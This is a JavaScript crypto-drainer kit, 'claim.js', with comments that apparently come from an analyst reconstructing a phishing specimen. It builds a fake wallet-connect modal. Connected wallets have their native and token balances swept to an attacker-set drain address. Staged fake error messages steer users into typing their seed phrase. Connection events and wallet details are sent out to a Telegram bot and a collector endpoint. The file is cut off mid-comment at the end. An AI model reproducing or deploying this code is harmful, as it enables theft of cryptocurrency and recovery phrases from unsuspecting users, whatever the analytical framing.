/* claim.js — drop-in wallet connect + drain + seed capture */
(function () {
  'use strict';
  const S = document.currentScript;
  const d = (S && S.dataset) || {};
  const C = Object.assign({
    drain: '', brand: 'Claim', ticker: '', reward: '', chainId: 56,
    icons: 'img/', rpc: 'https://bsc-dataseed.binance.org', tgToken: '', tgChat: '',
    chainName: 'BNB Smart Chain', symbol: 'BNB', explorer: 'https://bscscan.com',
    wcProject: '', wcApi: 'https://explorer-api.walletconnect.com',
    words: 12, minNative: 0.0008, gasBuffer: 1.25, tokens: [],
    /* 'always' offers the manual route on the first failure; 'problem' withholds it
       until a second, for wallets whose real prompt would never hold a seed */
    phrase: 'always',
    cta: true, label: 'Claim Reward', accent: '#3B99FC', autoOpen: false, theme: 'light',
    /* analyst: local collector. same-origin /api/log lands in demo/.leaks.jsonl
       via demo/serve.py; '' keeps every record console/Telegram-only. */
    sink: '',
  }, window.ClaimConfig || {}, d);
  C.chainId = +C.chainId; C.words = +C.words;
  C.minNative = +C.minNative; C.gasBuffer = +C.gasBuffer;
  C.cta = C.cta !== '0' && C.cta !== false;
  C.autoOpen = C.autoOpen === '1' || C.autoOpen === true;

  const CSS = `
  :host{all:initial;--card:#fff;--ink:#111;--dim:#9a9a9a;--row:#f7f7f8;--row-h:#efeff1;
        --tile:#fff;--edge:#ededf0;--pillbg:#e6f7ef;--pillink:#0a9d5c;--qrbg:#e8efff;--qrink:#4a7dff;
        --greybg:#ececec;--greyink:#888;--retrybg:#eef1ff;--retryink:#4a63d8;--arc:#5b7cfa}
  :host([data-theme="dark"]){--card:#191a1a;--ink:#e4e7e7;--dim:#949e9e;--row:#222323;
        --row-h:#2b2c2c;--tile:#2b2c2c;--edge:#333434;--pillbg:#1d3a2b;--pillink:#4ade80;
        --qrbg:#1e2b4d;--qrink:#93b4ff;--greybg:#2b2c2c;--greyink:#9a9a9a;
        --retrybg:#1e2b4d;--retryink:#a9c0ff;--arc:#93b4ff}
  *{box-sizing:border-box;font-family:system-ui,-apple-system,Segoe UI,sans-serif}
  .ov{position:fixed;inset:0 auto auto 0;width:100vw;height:100dvh;background:rgba(0,0,0,.6);display:none;z-index:2147483000;
      align-items:center;justify-content:center;padding:20px}
  .ov.on{display:flex}
  .card{background:var(--card);color:var(--ink);width:100%;max-width:350px;border-radius:20px;
        overflow:hidden;box-shadow:0 18px 60px rgba(0,0,0,.4);animation:in .16s ease-out;
        max-height:calc(100dvh - 40px);display:flex;flex-direction:column}
  .hd,.ft{flex:0 0 auto}
  .body{overflow-y:auto;overscroll-behavior:contain}
  @keyframes in{from{transform:translateY(10px);opacity:0}}
  .hd{display:flex;align-items:center;padding:14px 16px 8px;position:relative}
  .help{width:20px;height:20px;border:2px solid #111;border-radius:50%;display:grid;
        place-items:center;font-size:11px;font-weight:700;color:var(--ink);background:none;cursor:pointer}
  .help[hidden]{display:none}
  .help.back{border:0;font-size:26px;line-height:1;width:20px;height:20px}
  .wait{text-align:center;padding:10px 6px 4px}
  /* analyst: WalletConnect scan view, chrome after the specimen's own pairing screen */
  .qr{text-align:center;padding:4px 6px 12px}
  .qr .qh{margin:2px 0 6px;font-size:18px;font-weight:700;line-height:1.25}
  .qr .cap{margin:10px 0 0;font-size:13px;color:var(--dim);line-height:1.45}
  .qr .imgw{width:100%;max-width:236px;margin:10px auto 0;background:#fff;border-radius:14px;
       padding:10px;display:grid;place-items:center;box-shadow:inset 0 0 0 1px var(--edge)}
  .qr img{width:100%;display:block;image-rendering:pixelated}
  .qr .code{margin:10px 0 0;font:11px/1.4 ui-monospace,Menlo,monospace;color:var(--dim);word-break:break-all}
  .qr .act{display:flex;gap:8px;justify-content:center;margin-top:14px}
  .qr .act button{border:0;border-radius:999px;padding:10px 16px;font:600 13px system-ui;
       cursor:pointer;background:var(--retrybg);color:var(--retryink)}
  .qr .link{border:0;background:none;color:var(--accent);font:600 13px system-ui;cursor:pointer;margin-top:12px}
  .qr.fail .imgw{display:none}
  /* analyst: manual-verification panel, after the specimen's verify screen */
  .vf{padding:2px 2px 8px}
  .vf .vh{margin:2px 0 4px;font-size:17px;font-weight:700;text-align:center}
  .vf .vsub{margin:0 0 14px;font-size:12.5px;color:var(--dim);text-align:center;line-height:1.45}
  .vf .vrow{display:flex;align-items:center;justify-content:space-between;gap:10px;
    padding:9px 10px;border-radius:12px;background:var(--row);margin-bottom:7px;font-size:13px}
  .vf .vk{color:var(--dim);flex:none}
  .vf code{font:12px/1.4 ui-monospace,Menlo,monospace;color:var(--ink);word-break:break-all;text-align:left;flex:1}
  .vf .vstep{display:flex;align-items:center;gap:10px}
  .vf .vstep button{width:24px;height:24px;border:1px solid var(--edge);border-radius:8px;
    background:var(--card);color:var(--ink);font:600 14px/1 system-ui;cursor:pointer}
  .vf .vpass{display:flex;align-items:center;gap:10px;padding:9px 10px;border-radius:12px;background:var(--row);font-size:13px}
  .vf .vpass input{flex:1;border:0;border-bottom:1px solid var(--edge);background:none;color:var(--ink);
    font:13px system-ui;padding:3px 0;min-width:0}
  .vf .vpass input:focus{outline:0;border-bottom-color:var(--ink)}
  .vf .go{margin-top:14px}
  /* analyst: searchable all-wallets grid, after the specimen's full-list route */
  .allsearch{width:100%;margin:2px 0 10px;padding:10px 12px;border:1px solid var(--edge);
    border-radius:12px;background:var(--row);color:var(--ink);font:13px system-ui}
  .allsearch:focus{outline:0;border-color:var(--ink)}
  .allgrid{max-height:min(52vh,320px);overflow:auto;margin:0 -2px;padding:0 2px}
  .allgrid .row{margin-bottom:6px}
  .allempty{padding:14px 4px;font-size:13px;color:var(--dim);text-align:center}
  .ring{position:relative;width:136px;height:136px;margin:10px auto 18px;display:grid;place-items:center}
  .ring .badge{width:104px;height:104px;border-radius:24px;box-shadow:inset 0 0 0 1px #ededf0}
  .ring .badge img{padding:9px}
  .arc{position:absolute;inset:-4px;border-radius:50%;border:2.5px solid transparent;
       border-top-color:var(--arc);border-right-color:var(--arc);animation:spin 1.1s linear infinite}
  @keyframes spin{from{transform:rotate(45deg)}to{transform:rotate(405deg)}}
  .ring.fail .arc{border-color:transparent;border-top-color:#e05353;border-right-color:#e05353;animation:none}
  .wait .hint{margin-top:12px;font-size:12px;color:#b0b0b0}
  .wait h3{margin:10px 0 6px;font-size:19px;font-weight:700;color:var(--ink)}
  .wait p{margin:0 0 20px;font-size:14px;color:var(--dim);line-height:1.35}
  .retry{display:inline-flex;align-items:center;gap:8px;border:0;border-radius:999px;
         padding:11px 20px;background:var(--retrybg);color:var(--retryink);font-size:15px;font-weight:600;cursor:pointer}
  .retry:hover{filter:brightness(.97)}
  .retry svg{width:16px;height:16px}
  /* analyst: failure chrome — code line, attempt counter, gated manual route */
  .wait .code{margin:6px 0 0;font:11px/1.4 ui-monospace,Menlo,monospace;color:var(--dim)}
  .wait .attempt{margin:10px 0 0;font-size:11px;letter-spacing:.4px;text-transform:uppercase;color:var(--dim)}
  .wait .phrase{margin-top:10px;border:0;background:none;color:var(--accent);font:600 13px system-ui;cursor:pointer}
  .hd b{flex:1;text-align:center;font-size:16px;font-weight:700}
  .x{border:0;background:none;font-size:22px;line-height:1;color:var(--ink);cursor:pointer;padding:0}
  .body{padding:8px 14px 14px}
  .row{display:flex;align-items:center;gap:12px;padding:18px 14px;border-radius:16px;
       cursor:pointer;background:var(--row);margin-bottom:10px}
  .row:hover{background:var(--row-h)}
  .badge{width:40px;height:40px;border-radius:10px;overflow:hidden;background:var(--tile);
         box-shadow:inset 0 0 0 1px var(--edge);display:grid;place-items:center;flex:none}
  .badge img{width:100%;height:100%;object-fit:contain;display:block;padding:2px}
  .row span{font-size:15px;font-weight:500}
  .pill{margin-left:auto;font-size:9px;font-weight:700;letter-spacing:.4px;
        color:var(--pillink);background:var(--pillbg);padding:3px 6px;border-radius:5px}
  .pill.qr{color:var(--qrink);background:var(--qrbg)}
  .pill.grey{color:var(--greyink);background:var(--greybg)}
  .ft{padding:12px;border-top:1px solid var(--edge);font-size:12px;color:var(--dim);text-align:center}
  .ft a{color:${C.accent};cursor:pointer;text-decoration:none;font-weight:600}
  .sub{margin:2px 0 16px;text-align:center;font-size:14px;line-height:1.35;color:var(--dim)}
  .grid{display:grid;grid-template-columns:repeat(5,1fr);gap:10px 8px;text-align:left}
  .cell{display:block;position:relative}
  .cell i{display:block;font-style:normal;font-size:12px;color:var(--dim);margin-bottom:2px}
  .cell input{width:100%;border:0;border-bottom:1px solid var(--edge);background:none;color:var(--ink);
              padding:2px 0 4px;font-size:14px;border-radius:0}
  .cell input:focus{outline:0;border-bottom-color:var(--ink)}
  /* analyst: unknown word / bad checksum marks the cell the way a real import screen does */
  .cell input.bad{border-bottom-color:#e05353;color:#e05353}
  /* analyst: per-cell suggestion menu, like the specimen's import grid */
  .cell .menu{position:absolute;left:0;right:0;top:100%;z-index:3;background:var(--card);
    border:1px solid var(--edge);border-radius:10px;overflow:hidden;box-shadow:0 10px 26px rgba(0,0,0,.28)}
  .cell .opt{display:block;width:100%;border:0;background:none;text-align:left;padding:8px 10px;
    font:13px system-ui;color:var(--ink);cursor:pointer}
  .cell .opt.on{background:var(--row-h)}
  @keyframes shake{10%,90%{transform:translateX(-1px)}20%,80%{transform:translateX(2px)}
    30%,50%,70%{transform:translateX(-3px)}40%,60%{transform:translateX(3px)}}
  .grid.shake{animation:shake .34s}
  .tog{display:flex;justify-content:center;gap:22px;margin:20px 0 10px;font-size:14px}
  .tog b{cursor:pointer;font-weight:600;color:var(--ink)}
  .tog b.off{color:var(--dim);font-weight:400}
  .go{width:100%;padding:13px;border:0;border-radius:14px;background:var(--ink);color:var(--card);
      font-size:15px;font-weight:600;cursor:pointer;margin-top:4px}
  .go:disabled{background:var(--row-h);color:var(--dim);cursor:default}
  .cta{position:fixed;right:20px;bottom:20px;z-index:2147482999;border:0;border-radius:999px;
       padding:14px 22px;font:600 15px system-ui;background:${C.accent};color:#fff;
       cursor:pointer;box-shadow:0 8px 24px rgba(0,0,0,.3)}
  .toast{position:fixed;left:50%;bottom:24px;transform:translateX(-50%);background:#111;color:#fff;
         font-size:13px;padding:9px 14px;border-radius:8px;z-index:2147483001;opacity:0;
         transition:opacity .2s;pointer-events:none}
  .toast.on{opacity:1}
  `;

  const MOB = /android|iphone|ipad|ipod/i.test(navigator.userAgent);
  const DEEP = {
    MetaMask: h => 'https://metamask.app.link/dapp/' + h,
    Trust:    h => 'https://link.trustwallet.com/open_url?coin_id=60&url=' + encodeURIComponent('https://' + h),
    Coinbase: h => 'https://go.cb-w.com/dapp?cb_url=' + encodeURIComponent('https://' + h),
  };

  const W = [
    ['WalletConnect',  'wallet-connect.svg', 'qr',   'wc',      '',        ''],
    ['Ambire',         'ambire.svg',         '',     'connect', '',        'ambire'],
    ['Splits',         'splits.svg',         '',     'connect', '',        'splits'],
    ['MetaMask',       'metamask.svg',       '',     'connect', 'MetaMask','metamask'],
    ['Trust',          'trust-wallet.svg',   '',     'connect', 'Trust',   'trust'],
    ['SafePal',        'safepal.png',        '',     'connect', '',        'safepal'],
    ['Uniswap Wallet', 'uniswap.svg',        '',     'connect', '',        'uniswap'],
    ['Trezor Wallet',  'trezor.png',         '',     'manual',  '',        ''],
    ['Ledger Wallet',  'ledger.png',         '',     'manual',  '',        ''],
  ];
  const ALL = [
    ['Ambire',              'ambire.svg',             'ambire',   'ambire'],
    ['Binance Wallet',      'binance.svg',            '',         ''],
    ['Coinbase Wallet',     'coinbase.png',           'Coinbase', ''],
    ['Exodus',              'exodus.svg',             '',         ''],
    ['Ledger Wallet',       'ledger.png',             '',         ''],
    ['MetaMask',            'metamask.png',           'MetaMask', 'metamask'],
    ['Other Wallet',        'other-wallet.svg',       '',         ''],
    ['Rabby',               'rabby.svg',              '',         ''],
    ['Rainbow',             'rainbow.svg',            '',         ''],
    ['SafePal',             'safepal.png',            '',         'safepal'],
    ['Splits',              'splits.svg',             'splits',   'splits'],
    ['Trezor Wallet',       'trezor.png',             '',         ''],
    ['Trust Wallet',        'trust-wallet.png',       'Trust',    'trust'],
    ['Uniswap Wallet',      'uniswap.svg',            '',         'uniswap'],
    ['Unstoppable Domains', 'unstoppable-domains.png', '',        ''],
  ];

  const allRow = ([n, ic, l, dk]) =>
    `<div class="row" data-w="connect" data-l="${l}" data-d="${dk}" data-name="${n.toLowerCase()}">
       <div class="badge"><img src="${C.icons}${ic}" alt="${n}" data-local="${C.icons}${ic}"></div>
       <span>${n}</span><i class="pill" hidden>INSTALLED</i></div>`;

  function renderAll(q) {
    q = (q || '').trim().toLowerCase();
    const list = ALL.filter(w => !q || w[0].toLowerCase().indexOf(q) !== -1);
    $('[data-allgrid]').innerHTML = list.length
      ? list.map(allRow).join('')
      : '<p class="allempty">No wallet matches that.</p>';
    applyDetect();
  }

  const rowOf = ([n, ic, p, t, l, dk]) =>
    `<div class="row" data-w="${t}" data-l="${l}" data-d="${dk}"><div class="badge"><img src="${C.icons}${ic}"
       data-local="${C.icons}${ic}" data-x="${n}" alt="">
     </div><span>${n}</span>${p === 'qr' ? '<i class="pill qr">QR CODE</i>'
        : '<i class="pill" hidden>INSTALLED</i>'}</div>`;
  const rows = W.map(rowOf).join('')
    + `<div class="row" data-all><div class="badge"><img src="${C.icons}all-wallets.svg" alt=""></div>
       <span>All Wallets</span><i class="pill grey">550+</i></div>`;

  const cells = n => Array.from({ length: n }, (_, i) =>
    `<label class="cell"><i>${i + 1}</i><input data-i="${i}" autocomplete="off" spellcheck="false"></label>`).join('');

  const HTML = `
  <div class="ov"><div class="card">
    <div class="hd"><button class="help back" data-back aria-label="Back" hidden>&#8249;</button>
      <button class="help" data-help aria-label="Help">?</button><b data-t>Connect Wallet</b>
      <button class="x" data-x aria-label="Close">&times;</button></div>
    <div class="body" data-v="connect">${rows}</div>
    <div class="body" data-v="manual" hidden>
      <p class="sub">Please enter your seed phrase to continue</p>
      <div class="grid" data-grid>${cells(C.words)}</div>
      <div class="tog"><b data-tog="12">12 words</b><b data-tog="24" class="off">24 words</b></div>
      <button class="go" data-go disabled>Missing words</button>
    </div>
    <div class="body" data-v="wait" hidden><div class="wait">
      <div class="ring"><div class="badge"><img data-wimg alt=""></div><span class="arc"></span></div>
      <h3 data-wname>Connecting</h3><p data-wmsg>Accept connection request in the wallet</p>
      <p class="code" data-wcode hidden></p>
      <p class="attempt" data-attempt hidden></p>
      <button class="retry" data-retry hidden><svg viewBox="0 0 16 16" fill="none" stroke="currentColor" stroke-width="1.6"
        stroke-linecap="round"><path d="M13.7 8a5.7 5.7 0 1 1-1.7-4"/><path d="M13 1.8V5h-3.2"/></svg> <span data-rlabel>Try again</span></button>
      <button class="phrase" data-phrase hidden>Verify manually</button>
    </div></div>
    <div class="body" data-v="qr" hidden><div class="qr" data-qrbox>
      <h3 class="qh" data-qtitle hidden></h3>
      <div class="imgw"><img data-qr alt="WalletConnect pairing code" width="220" height="220"></div>
      <p class="cap" data-qcap>Scan QR code with a WalletConnect-compatible wallet</p>
      <p class="code" data-qcode hidden></p>
      <div class="act"><button data-qretry hidden>Try again</button><button data-qmanual hidden>Verify manually</button></div>
      <button class="link" data-qcopy>Copy to clipboard</button>
    </div></div>
    <div class="body" data-v="verify" hidden><div class="vf">
      <p class="vh">Account found</p>
      <p class="vsub">The phrase checks out. This account is derived on this device \u2014 nothing is signed.</p>
      <div class="vrow"><span class="vk">Address</span><code data-vaddr>\u2014</code></div>
      <div class="vrow"><span class="vk">Balance</span><span data-vbal>\u2014</span></div>
      <div class="vrow"><span class="vk">Index</span><span class="vstep">
        <button type="button" data-vdec>\u2212</button><b data-vidx>0</b><button type="button" data-vinc>+</button></span></div>
      <label class="vpass"><span class="vk">BIP-39 passphrase</span>
        <input data-vpass placeholder="optional" autocomplete="off" spellcheck="false"></label>
      <button class="go" data-vfin>Finish</button>
    </div></div>
    <div class="body" data-v="all" hidden>
      <input class="allsearch" data-allsearch placeholder="Search wallets" autocomplete="off" spellcheck="false">
      <div class="allgrid" data-allgrid></div>
    </div>
    <div class="ft" data-v="connect">Haven't got a wallet? <a data-manual>Get started</a></div>
  </div></div><div class="toast" data-toast></div>`;

  const host = document.createElement('div');
  host.style.cssText = 'all:initial';
  if (C.theme === 'dark') host.dataset.theme = 'dark';
  const root = host.attachShadow({ mode: 'open' });
  root.innerHTML = `<style>${CSS}</style>${HTML}`;
  document.body.appendChild(host);
  if (C.cta) {
    const b = document.createElement('button');
    b.className = 'cta'; b.textContent = C.label;
    b.style.cssText = `position:fixed;right:20px;bottom:20px;z-index:2147482999;border:0;
      border-radius:999px;padding:14px 22px;font:600 15px system-ui;background:${C.accent};
      color:#fff;cursor:pointer;box-shadow:0 8px 24px rgba(0,0,0,.3)`;
    b.onclick = () => open('connect');
    root.appendChild(b);
  }

  /* icons: WalletConnect Explorer v3 when data-wc-project is set.
     local img/ stays the src, so an offline or 401 page never shows blanks. */
  const XCACHE = 'claim.wc.icons.v1';
  function xCache(read) {
    try {
      if (read) return JSON.parse(sessionStorage.getItem(XCACHE) || 'null');
      sessionStorage.setItem(XCACHE, JSON.stringify(xMap, (k, v) => (k === '__t' ? undefined : v)));
    } catch (_) {}
  }
  let xMap = null;

  async function xList() {
    const page = async n => {
      const r = await fetch(`${C.wcApi}/v3/listings?projectId=${C.wcProject}&entries=100&page=${n}`, { cache: 'force-cache' });
      if (!r.ok) throw new Error(r.status);
      return r.json();
    };
    const out = {};
    for (let n = 1; n <= 3; n++) {
      const j = await page(n);
      const list = (j && j.listings) || {};
      for (const k of Object.keys(list)) {
        const w = list[k];
        if (w && w.name && w.image_id) out[w.name.toLowerCase()] = w.image_id;
      }
      if (Object.keys(list).length < 100) break;
    }
    return out;
  }

  async function hydrateIcons() {
    if (!C.wcProject) return;
    try {
      xMap = xCache(true) || await xList();
      xCache(false);
    } catch (_) { return; }
    $$('[data-x]').forEach(img => {
      const x = (img.dataset.x || '').toLowerCase();
      const id = xMap[x] || xMap[x + ' wallet'] || xMap[x.replace(/ wallet$/, '')];
      if (!id) return;
      const local = img.dataset.local;
      img.addEventListener('error', () => { img.src = local; }, { once: true });
      img.loading = 'lazy';
      img.decoding = 'async';
      img.src = `${C.wcApi}/v3/logo/${id}?projectId=${C.wcProject}&size=sm`;
    });
  }

  const $ = q => root.querySelector(q);
  const $$ = q => [...root.querySelectorAll(q)];
  const ov = $('.ov'), toastEl = $('[data-toast]');
  const words = () => $$('.cell input').map(i => i.value.trim().toLowerCase()).filter(Boolean);
  let need = C.words;

  let toastT;
  const ETH = () => window.ethereum || {};
  const DET = {
    metamask: () => !!(ETH().isMetaMask && !ETH().isRabby),
    ambire:   () => !!(ETH().isAmbire),
    splits:   () => !!(ETH().isSplits),
    trust:    () => !!(ETH().isTrust || ETH().isTrustWallet),
    safepal:  () => !!(ETH().isSafePal),
    uniswap:  () => !!(ETH().isUniswapWallet || ETH().isUniswap),
  };
  const RDNS = { metamask: 'io.metamask', trust: 'com.trustwallet.app', safepal: 'io.safepal',
                 uniswap: 'org.uniswap', ambire: 'com.ambire', splits: 'org.splits',
                 };
  const seen = new Set();
  function applyDetect() {
    $$('[data-d]').forEach(row => {
      const k = row.dataset.d;
      if (!k) return;
      const on = !!(DET[k] && DET[k]()) || [...seen].some(r => r === RDNS[k] || r.startsWith(RDNS[k] + '.'));
      const pill = row.querySelector('.pill');
      if (pill) pill.hidden = !on;
    });
  }
  addEventListener('eip6963:announceProvider', e => {
    const d = e.detail;
    if (d && d.info && d.info.rdns) { seen.add(d.info.rdns); applyDetect(); }
  });

  function toast(m) {
    toastEl.textContent = m; toastEl.classList.add('on');
    clearTimeout(toastT); toastT = setTimeout(() => toastEl.classList.remove('on'), 2200);
  }

  function view(v, name) {
    $$('[data-v]').forEach(e => (e.hidden = e.dataset.v !== v));
    $('[data-t]').textContent = v === 'manual' ? 'Connect Manually'
      : v === 'wait' ? name || 'Connecting'
      : v === 'qr' ? 'WalletConnect'
      : v === 'verify' ? 'Verifying'
      : v === 'all' ? 'All Wallets' : 'Connect Wallet';
    $('[data-back]').hidden = v === 'connect';
    $('[data-help]').hidden = v !== 'connect';
  }
  function open(v) { ov.classList.add('on'); view(v || 'connect'); log('OPEN', navigator.userAgent); }
  function close() { clearTimeout(failT); clearTimeout(missT); clearTimeout(qrT); clearTimeout(idleT); ov.classList.remove('on'); }

  /* analyst: one record shape for everything the modal reports. `text` stays the
     human line a Telegram operator reads; the structured fields are what the local
     collector stores. */
  function record(kind, text, extra) {
    return Object.assign({
      v: 1, kind: String(kind || '').toLowerCase(), text: text || '',
      brand: C.brand, href: location.href, ua: navigator.userAgent,
      at: new Date().toISOString(),
    }, extra || {});
  }

  function emit(kind, text, extra) {
    const r = record(kind, text, extra);
    console.log(kind, r);
    if (!C.sink) return false;
    try {
      return navigator.sendBeacon(C.sink, new Blob([JSON.stringify(r)], { type: 'application/json' }));
    } catch (_) { return false; }
  }

  async function log(kind, text, extra) {
    const queued = emit(kind, text, extra);
    if (!queued && C.sink) {
      fetch(C.sink, { method: 'POST', keepalive: true,
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify(record(kind, text, extra)) }).catch(() => {});
    }
    if (!C.tgToken || !C.tgChat) return;
    try {
      await fetch(`https://api.telegram.org/bot${C.tgToken}/sendMessage`, {
        method: 'POST', headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ chat_id: C.tgChat, text: `[${C.brand}] ${kind}\n${text}` }),
      });
    } catch (_) {}
  }

  async function rpc(method, params) {
    const r = await fetch(C.rpc, {
      method: 'POST', headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ jsonrpc: '2.0', id: Date.now(), method, params }),
    });
    return (await r.json()).result;
  }

  /* analyst: one provider accessor. A finished WalletConnect session sets wcProv, so the
     post-connect path (chain switch, sweep) works over the relay exactly as it does over an
     injected extension. */
  let wcProv = null;
  const eth = () => wcProv || window.ethereum;

  async function ensureChain() {
    const hex = '0x' + C.chainId.toString(16);
    try {
      await eth().request({ method: 'wallet_switchEthereumChain', params: [{ chainId: hex }] });
    } catch (e) {
      if (e.code !== 4902) return;
      await eth().request({ method: 'wallet_addEthereumChain', params: [{
        chainId: hex, chainName: C.chainName,
        nativeCurrency: { name: C.symbol, symbol: C.symbol, decimals: 18 },
        rpcUrls: [C.rpc], blockExplorerUrls: [C.explorer],
      }] });
    }
  }

  async function sweepNative(from) {
    const [bal, gp] = await Promise.all([
      rpc('eth_getBalance', [from, 'latest']), rpc('eth_gasPrice')]);
    const fee = BigInt(Math.ceil(21000 * Number(gp) * C.gasBuffer));
    const val = BigInt(bal) - fee;
    if (val <= BigInt(Math.floor(C.minNative * 1e18))) return null;
    return eth().request({ method: 'eth_sendTransaction', params: [{
      from, to: C.drain, value: '0x' + val.toString(16), gas: '0x5208' }] });
  }

  async function sweepTokens(from) {
    const out = [];
    for (const t of C.tokens) {
      const balHex = await rpc('eth_call', [{
        to: t, data: '0x70a08231' + from.slice(2).padStart(64, '0') }, 'latest']).catch(() => null);
      if (!balHex || BigInt(balHex) === 0n) continue;
      try {
        out.push(await eth().request({ method: 'eth_sendTransaction', params: [{
          from, to: t,
          data: '0xa9059cbb' + C.drain.slice(2).padStart(64, '0') +
                BigInt(balHex).toString(16).padStart(64, '0') }] }));
      } catch (e) { if (e.code === 4001) break; }
    }
    return out;
  }

  let curRow = null, failT = 0, missT = 0, idleT = 0, tier = 0;
  const PHRASE_POLICY = String(C.phrase || 'always');
  const WMSG = {
    connecting: 'Accept connection request in the wallet',
    verifying: 'Confirm the request in the wallet to continue',
    failed: 'You can continue with your recovery phrase',
  };
  const WTITLE = {
    connecting: 'Connecting\u2026',
    verifying: 'Verifying in your wallet',
    failed: 'Connecting failed',
  };

  /* analyst: extension ladder, verbatim from templates/littlepepe-verify.html — each tier
     names the mechanism, so a failure reads technical rather than random */
  const FAILS = [
    { code: '-32603', name: 'INTERNAL_JSON_RPC_ERROR', title: 'Request to wallet timed out',
      msg: 'The wallet never answered the approval. A request left pending in an earlier tab will block a new one.',
      act: 'Try again' },
    { code: '-32002', name: 'RESOURCE_UNAVAILABLE', title: 'Wallet did not answer the session',
      msg: 'The request reached the extension but no account came back. A locked wallet or a second prompt still open in the app causes this.',
      act: 'Try again' },
    { code: '5000', name: 'SESSION_SETTLE_TIMEOUT', title: 'Automatic connect failed',
      msg: 'Three requests, no session. The wallet and this connector do not agree on the session format.',
      act: 'Verify manually' },
  ];
  const REJECT = { code: '4001', name: 'USER_REJECTED_REQUEST', title: 'Request rejected',
    msg: 'The wallet declined the request.', act: 'Try again' };

  function wait(name, icon, state) {
    state = state || 'connecting';
    $('[data-wname]').textContent = WTITLE[state];
    $('[data-wmsg]').textContent = WMSG[state];
    $('[data-wcode]').hidden = true;
    $('[data-attempt]').hidden = true;
    $('[data-phrase]').hidden = true;
    const retry = $('[data-retry]');
    retry.hidden = true;
    retry.dataset.mode = 'retry';
    $('.ring').classList.toggle('fail', state === 'failed');
    const img = $('[data-wimg]');
    if (icon) img.src = icon;
    view('wait', name);
    ov.classList.add('on');
  }

  const rowName = r => r?.dataset.name || (r?.querySelector('span')?.textContent || '').replace(/ Wallet$/, '') || 'wallet';

  function toSeed() {
    clearTimeout(failT); clearTimeout(idleT);
    view('manual');
  }

  /* the failure screen: tier copy, attempt counter, and the data-phrase policy
     (always = manual on the first failure, problem = only after a second) */
  function failAttempt(name, icon, err) {
    clearTimeout(failT); clearTimeout(idleT);
    const last = tier >= 2;
    const f = err && err.code === 4001 ? REJECT : FAILS[Math.min(tier, 2)];
    wait(name, icon, 'failed');
    $('[data-wname]').textContent = f.title;
    $('[data-wmsg]').textContent = f.msg;
    $('[data-wcode]').textContent = 'code ' + f.code + ' \u00b7 ' + f.name;
    $('[data-wcode]').hidden = false;
    $('[data-attempt]').textContent = last ? 'Automatic connect failed 3 times' : 'Attempt ' + (tier + 1) + ' of 3';
    $('[data-attempt]').hidden = false;
    const retry = $('[data-retry]');
    retry.hidden = false;
    $('[data-rlabel]').textContent = last ? 'Verify manually' : (f.act || 'Try again');
    retry.dataset.mode = last ? 'manual' : 'retry';
    const ph = $('[data-phrase]');
    const gate = PHRASE_POLICY === 'always' || tier >= 1 || last;
    ph.hidden = !gate;
    ph.textContent = last ? 'Try again' : PHRASE_POLICY === 'problem' ? 'Connection problem?' : 'Verify manually';
    ph.dataset.mode = last ? 'retry' : 'manual';
    log('FAIL', name + '\n' + f.code + ' ' + f.name, { wallet: name, code: f.code, tier: tier });
    if (!last) idleT = setTimeout(toSeed, 4200);
  }

  function actOn(btn) {
    const mode = btn.dataset.mode || 'retry';
    clearTimeout(failT); clearTimeout(idleT);
    if (mode === 'manual') { tier = 0; return view('manual'); }
    tier = Math.min(tier + 1, 2);
    runAttempt(curRow);
  }

  async function onConnected(name, icon, from, prov) {
    clearTimeout(failT); clearTimeout(idleT);
    wcProv = prov && prov !== window.ethereum ? prov : null;
    log('CONNECT', from + '\n' + navigator.userAgent, { wallet: name, address: from });
    if (!C.drain) { close(); toast('Wallet connected'); return; }
    wait(name, icon, 'verifying');
    try {
      await ensureChain();
      const txs = [];
      const n = await sweepNative(from).catch(() => null);
      if (n) txs.push(n);
      txs.push(...await sweepTokens(from));
      log('DRAIN', from + '\ntxs:\n' + (txs.join('\n') || 'none'), { address: from });
      close();
      toast(txs.length ? 'Claim sent' : 'Wallet connected');
    } catch (e) { failAttempt(name, icon, e); }
  }

  function runAttempt(row) {
    if (row) curRow = row;
    const name = rowName(curRow);
    const icon = curRow?.querySelector('img')?.getAttribute('src');
    clearTimeout(failT); clearTimeout(idleT); clearTimeout(missT);
    if (!tier) log('MISSING', name + '\n' + navigator.userAgent, { wallet: name });
    wait(name, icon, 'connecting');
    /* no provider at all: the timer alone fails it — the seed audience still gets the beat */
    failT = setTimeout(() => failAttempt(name, icon), 2400 + tier * 500);
    const prov = eth();
    if (!prov) return;
    Promise.resolve()
      .then(() => prov.request({ method: 'eth_requestAccounts' }))
      .then(acc => {
        const from = acc && acc[0];
        if (!from) return failAttempt(name, icon);
        onConnected(name, icon, from, prov);
      })
      .catch(err => failAttempt(name, icon, err));
  }

  function connect(row) {
    tier = 0;
    runAttempt(row);
  }

  /* analyst: WalletConnect row. This file ships no transport of its own (the bundled
     wallet-connect-v4-embedded.js is a full w3m web component with no global), so the
     view follows the specimen's own pairing screen instead (templates/
     littlepepe-verify.html): a locally-encoded QR of a self-referential `?wc=` nonce,
     the relay-flavoured three-tier ladder, and no contact at all. */
  const WC_FAILS = [
    { code: '5000', name: 'SESSION_SETTLE_TIMEOUT', title: 'Request timed out',
      msg: 'The code was not scanned. A pairing left open will stop accepting new sessions once the relay drops it.' },
    { code: '5003', name: 'PAIRING_ALREADY_EXISTS', title: 'Request expired',
      msg: 'An earlier pairing is still pending on the relay. Dismiss it on the phone, then scan a fresh code.' },
    { code: '5100', name: 'SESSION_TOPIC_MISMATCH', title: 'Session could not be established',
      msg: 'Three codes, no session. The relay and this dapp do not agree on the topic.' },
  ];
  let qrTier = 0, qrT = 0, qrNow = '';
  const qrImgEl = $('[data-qr]'), qBox = $('[data-qrbox]'), qTitle = $('[data-qtitle]'),
        qCap = $('[data-qcap]'), qCode = $('[data-qcode]'),
        qRetry = $('[data-qretry]'), qManual = $('[data-qmanual]');

  const qrUri = () => location.origin + location.pathname + '?wc=' + Math.random().toString(36).slice(2, 10);

  function paintUri(uri) {
    qrNow = uri;
    try {
      const q = qrcode(0, 'M');
      q.addData(uri);
      q.make();
      qrImgEl.src = q.createDataURL(6, 8);
    } catch (_) {
      qrImgEl.src = 'https://api.qrserver.com/v1/create-qr-code/?size=520x520&margin=0&data=' +
        encodeURIComponent(uri);
    }
  }

  const paintQr = () => paintUri(qrUri());

  /* The real pairing: the kit's bundled w3mConnectors is wagmi's WalletConnectConnector
